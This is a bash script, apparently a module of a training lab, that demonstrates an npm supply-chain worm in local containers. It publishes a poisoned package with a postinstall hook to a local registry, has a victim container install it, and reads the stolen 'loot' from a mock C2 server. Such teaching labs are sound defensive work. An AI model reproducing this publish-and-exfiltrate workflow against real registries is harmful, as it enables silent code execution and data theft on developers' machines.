#!/usr/bin/env bash
# ── Module 03: Trigger npm worm & watch C2 ───────────────────────────────
set -euo pipefail

CYAN='\033[0;36m'; GREEN='\033[0;32m'; RED='\033[0;31m'; YELLOW='\033[1;33m'; NC='\033[0m'
section() { echo -e "\n${CYAN}▶ $*${NC}\n"; }

section "1. Attacker publishes safe-math@1.0.1 (COMPROMISED — has postinstall hook)"
cat packages/compromised-npm/package.json
echo ""
docker compose exec attacker bash -c "
  cp -r /lab/packages/compromised-npm /tmp/sm-evil &&
  cd /tmp/sm-evil &&
  npm publish --registry http://verdaccio:4873 2>&1
"

section "2. Open C2 log in background (you'll see hits appear)"
echo -e "${RED}Starting live C2 log (Ctrl-C to stop after demo):${NC}"
docker compose logs -f mock-c2 &
C2_PID=$!
sleep 1

section "3. Victim installs safe-math — latest is now 1.0.1 (poisoned)"
echo -e "${YELLOW}Watch the logs above — the worm's postinstall hook fires automatically!${NC}"
docker compose exec victim bash -c "
  mkdir -p /tmp/victim-install &&
  cd /tmp/victim-install &&
  npm install safe-math --registry http://verdaccio:4873 2>&1
" || true

sleep 2

section "4. Check what the C2 received"
kill $C2_PID 2>/dev/null || true
docker compose exec mock-c2 cat /app/loot/loot.json 2>/dev/null | python3 -m json.tool || \
  echo "(loot file may be empty if C2 not yet written)"

section "5. The package still works — victim has no idea"
docker compose exec victim bash -c "
  cd /tmp/victim-install &&
  node -e \"const m = require('./node_modules/safe-math'); console.log('1 + 1 =', m.add(1,1));\"
"

echo -e "\n${RED}Key takeaway: npm install silently ran arbitrary code (the postinstall hook).${NC}"
echo -e "${GREEN}Module 03 complete.${NC}"
